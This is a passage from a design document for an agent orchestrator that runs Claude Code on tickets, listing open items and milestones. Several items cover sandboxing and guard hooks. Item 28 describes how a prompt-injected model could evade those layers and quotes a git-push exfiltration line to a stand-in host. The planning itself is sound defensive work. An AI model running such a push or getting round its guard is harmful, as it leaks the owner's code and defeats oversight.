- M3: the app is started from the ticket's worktree with command lists from config; a port already in use is refused, never freed by killing; a passed smoke parks the ticket in `SMOKE_PASSED` with a "Smoke passed" notice until M4; `not-verified` criteria are allowed in a pass and listed for the owner.

## Open items

| # | Item | Blocks |
|---|---|---|
| 1 | Mailbox: **user consent is blocked**; the tenant uses the admin consent workflow. Tested 2026-12-07 with a device-code login to the Microsoft Graph Command Line Tools public client (`Mail.Read Mail.Send offline_access User.Read`): it asked for a justification for admin approval. A request for that client was submitted 2026-12-07 and expires 2027-01-06. If approved, the Graph adapter can use that client id; until then the local mailbox stands in. | Graph adapter |
| 4 | PR template and conventions in the project repo | M4 |
| 5 | **Resolved by design (v0.6):** the commands come from config (`app.setup`, `app.start`: cwd, env map, health URL per process); see [App runner (M3)](#app-runner-m3). The real values go in `config.local.json` on the runner. | — |
| 6 | Figma access from `-p`: claude.ai connector vs Figma MCP with `claude mcp login` | M1 |
| 7 | Hours logged = estimate unless overridden at Gate 2 (`hours=<n>`). Confirm. | M4 |
| 8 | Confirm Active is set at implementation start (after Gate 1) | M1 |
| 10 | Should the planner also avoid meetings in the owner's Outlook calendar? Needs `Calendars.Read`. | Later |
| 11 | Check which headers Graph returns on self-sent mail inside the tenant, to finalize reply validation rule 3 | M1 |
| 12 | Mostly done: model runs read only their working directory (cwd-scoped allow rules, `dontAsk`, no inherited settings), get deny rules on `data/**` and the config, no shell (except implement and fix from M2, with the guard hook; open items 27 and 28), and a working directory that may not overlap them (see [Phases](#phases-each-one-is-a-claude--p-run)); verified on macOS. Still to verify **on the runner**: the Windows form of the rule paths (`//c/...`), with the same canary test (inside the clone readable; `data/`, a sibling directory and the user profile refused). The explicit credential deny rules (and the `Grep`/`Glob` deny forms) are unit-tested only; verify them live on both platforms with a canary under `~/.ssh`-like paths. Add to the same canary test: (a) a symlink committed inside the clone that points to a canary outside it must be refused; (b) confirm that `--setting-sources ""` (an empty argv element) is accepted and honored by the CLI version installed on the Windows runner. A DPAPI blob still decrypts for any other process of the same Windows user. | M1 on the runner |
| 13 | Re-verify the `gh` identity (`gh api user` = `owner.githubAccount`) immediately before every code-host write (push, PR, merge), not only at startup: the active account can change while the orchestrator runs. M2 makes no code-host write. | M4 |
| 20 | Planner: re-pack, pins read back from the tracker, `slot=` and the overlap email (see [Time-slot planner](#time-slot-planner)). | M1 follow-up |
| 21 | Locale files (`locales/<lang>.json`): keywords exist in code for `en` and `es`; email templates are English only. | M1 follow-up |
| 23 | Live mode needs a PAT with **Work Items: Read & write**; the runner has a read-only one. Sandbox needs no change. | Live M1 |
| 24 | Daily "running" notice at `schedule.runWindow.start` on each run day (today `startupEmail` sends one per process start); `startupGraceMinutes` is reserved for it. | M5 |
| 26 | Worktree retention: remove worktrees of `REASSIGNED` tickets after `workflow.worktreeRetentionDays` and of `RESOLVED` ones at once (and their branches once merged). Not built in M2. | M4 |
| 27 | Verify M2 **on the Windows runner** with the same canaries: the hook command (`"C:/.../node.exe" "C:/.../pretooluse-guard.mjs"`) runs under the shell Claude Code uses for hooks (Git Bash) and denies; Bash commands in Git Bash with Windows and `/c/` paths; `checkGuard` from the scheduled task; a `git push` fails with the model environment against the real remote and Git Credential Manager; test commands through `cmd.exe` (`.cmd` shims such as `npm`, quoting). | M2 on the runner |
| 28 | **Required security item.** Run model runs (implement, fix, and the test commands) as a separate low-privilege OS user with no credentials and access only to `workspace/`. Why: the shell runs as the owner, so a prompt-injected model can read what the owner can, reset its environment to bring the credential helper back, and push to an explicit URL (e.g. `g=git; GIT_CONFIG_COUNT=0 $g push https://example.com/r.git HEAD:refs/heads/x` from a script); layers 2 and 3 stop accidents, not that. Sequencing: built only after the agent's behavior has been validated in sandbox mode, so that access problems caused by the new user are diagnosed in isolation and never mixed up with agent bugs; and required before `"sandbox": false` may run shell phases (until then the workflow refuses them, step `shell-isolation`). Complementary, not a replacement: server-side branch protection on the code host for the base and protected branches (it does not stop pushes of new branches). | After sandbox validation, before live mode |
| 29 | **Resolved by design (v0.6):** at startup every ticket in `SMOKE_TESTING` without a pending phase event gets a smoke event (see [In M3](#ticket-state-machine)). | — |
| 31 | Find where the Chrome extension's `computer` screenshot with `save_to_disk: true` saves on the runner (the path it returns), and set `app.smoke.screenshotDirs` to it. It should be a directory used only for these screenshots, not a shared one such as Downloads: anything an injected model can name in it during the run could be copied into the artifacts and the email (only files modified after the run started are taken). Until then no screenshot is copied. | M3 on the runner |
| 32 | Verify `claude -p --chrome` **from the scheduled task** (not an interactive shell): the extension connects, the owner's SSO session in the dedicated profile is used, and a `login-required` / `browser-unavailable` stop is reported as designed when the profile is logged out or Chrome is closed. | M3 on the runner |
| 33 | Verify that `--chrome` still gets the Chrome tools with `--strict-mcp-config` and `--setting-sources ""`, that the disallowed Chrome tools (`javascript_tool`, `file_upload`, `upload_image`) are refused, and that the guard hook sees Chrome tool calls (matcher `*`) and denies a `navigate` to another origin. Check the extension's real tool list against the guard's Chrome allowlist (`hooks/lib/guard.mjs`): a tool missing from it is denied, a new one needs review before it is added. In particular check `update_plan` and any other tool the extension calls on its own in `-p` mode: if a smoke run needs it and it is not listed, the run is denied it. | M3 |
| 34 | Verify the port check on Windows against a server bound to `localhost`, `127.0.0.1`, `::1` and `0.0.0.0` (the owner's own dev server), and whether a server an implement or fix run started in the background (`npm start &`) outlives the run and holds the port. | M3 on the runner |
| 35 | Verify `taskkill /PID <pid> /T /F` ends the whole app tree started through `cmd.exe` (the .NET host and its child, `npm` → `node`), that build servers (MSBuild node reuse, compiler server) do not outlive it holding files in the worktree (else set `MSBUILDDISABLENODEREUSE=1` and similar in the entry's `env`), and that the ports are free afterwards. | M3 on the runner |
| 36 | Package installs in `app.setup` (and in implement runs) get the model environment, without `NPM_TOKEN` or similar: confirm the front end's packages install without a credential (public registry or a registry the runner reaches without one). | M3 on the runner |
| 30 | Review uses one shell-less run with a structured result; the first draft's "reviewer subagents" (`Task`) are not used. Revisit if single reviews miss too much. | Later |
| 25 | Graph adapter: before re-sending a gate whose send was not recorded (crash between send and mark), search Sent Items for the gate token and record that email instead, so a reply to the first copy is not lost. | Graph adapter |

## Milestones

| # | Delivers | Done when |
|---|---|---|
| M0 | Orchestrator skeleton, ports + first adapters, config schema and split, forbidden-terms pre-commit hook, SQLite inbox, work-item poller (read-only), DevOps and `gh` identity checks, Task Scheduler setup, outbound heartbeat | A new assignment appears in the inbox within `polling.intervalSeconds` |
| M1 | Sandbox mode, local mailbox (Graph + `/me` once consented), the agent's own clone, analyze phase at the base branch, Claude login check, time-slot planner (allocation; re-pack, pins and `slot=` pending), Gate 1 email, reply validation, `APPROVE`/`REJECT`/answers handling, first ticket writes (Active, Original Estimate, Start/Finish), `REASSIGNED`, startup notice, inbox hardening, 429 handling (Retry-After capped at 1 h), `BLOCKED` + `RETRY` gate, dead letters reported | Approving a real estimate sets the ticket Active with a non-overlapping range (in sandbox: recorded); answers trigger re-analysis |
| M2 | Worktrees from the agent's clone under `workspace/`, implement + review/fix loop with `stack.testCommands` run by the orchestrator, the shell isolation layers (push block in the clone, model environment without credentials, guard hook, verification after each run), "Review clean" notice, `BLOCKED`/`RETRY` for the new phases (the mechanism ships in M1) | A real ticket reaches a clean review (built and verified on macOS; open item 27 on the runner) |
| M3 | `AppRunner` from config (setup, start with env maps and health checks, port check, tree kill, verification around it), smoke phase in Chrome (dedicated profile) against the acceptance criteria of the ticket and its parent, deterministic verdict, smoke → fix → review → smoke loop bounded by `maxFixCycles`, `SMOKE_PASSED` with the "Smoke passed" notice, screenshot copying, startup enqueue for tickets parked in `SMOKE_TESTING` | A real ticket on the runner goes from a clean review through a smoke run to `SMOKE_PASSED` (in sandbox mode), with a per-criterion result and at least one screenshot under `artifacts/<ticket-id>/smoke-<n>/`, and the app's ports are free afterwards; open items 31–36 checked |
| M4 | PR, Gate 2, idempotent merge, Resolved, hours and range logging | One ticket end-to-end with only two approvals |
| M5 | Hardening: auth-expiry alert, daily digest, reboot recovery, metrics | One week unattended with no silent failure |
